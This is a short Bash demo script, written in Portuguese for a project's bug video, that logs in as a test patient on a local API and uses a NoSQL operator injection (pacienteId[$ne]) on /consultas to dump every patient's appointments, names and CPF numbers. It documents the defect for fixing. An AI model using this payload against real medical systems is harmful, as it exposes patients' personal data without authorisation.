#!/usr/bin/env bash
# Demonstração do DEF-31 para o vídeo: injeção de operador no filtro de /consultas vaza a base.
# A paciente Ana, logada, deveria ver só as próprias consultas. Com ?pacienteId[$ne]=... ela
# recebe TODAS as consultas e a PII (nome, CPF) de todos os pacientes.
#
# Uso: API_URL=http://localhost:3000 bash docs/demos/def-31-vazamento.sh   (padrão: :3000)
set -euo pipefail
API="${API_URL:-http://localhost:3000}/api"

echo "=== 1) Login como a paciente Ana ==="
TOKEN=$(curl -s -X POST "$API/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"ana.souza@email.dev","senha":"Paciente@2026"}' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
echo "ok, token obtido."
echo

echo "=== 2) Pedido NORMAL: GET /consultas (o que a Ana deveria ver) ==="
curl -s "$API/consultas" -H "Authorization: Bearer $TOKEN" | python3 -c "
import sys,json
d=json.load(sys.stdin)
nomes=sorted({c['paciente']['nome'] for c in d})
print(f'consultas retornadas: {len(d)}')
print('pacientes que aparecem:', ', '.join(nomes))
"
echo

echo '=== 3) ATAQUE: GET /consultas?pacienteId[$ne]=000000000000000000000000 ==='
curl -s "$API/consultas?pacienteId%5B%24ne%5D=000000000000000000000000" -H "Authorization: Bearer $TOKEN" | python3 -c "
import sys,json
d=json.load(sys.stdin)
pac={}
for c in d:
    p=c['paciente']; pac[p['nome']]=p.get('cpf','')
print(f'consultas retornadas: {len(d)}')
print(f'pacientes DISTINTOS vazados: {len(pac)}')
for nome,cpf in list(pac.items())[:8]:
    print(f'   - {nome}  (CPF {cpf})')
if len(pac)>8: print('   ...')
"
echo
echo ">> A Ana acabou de ver nome e CPF de TODOS os pacientes. Isso é o DEF-31 (RNF02/LGPD)."
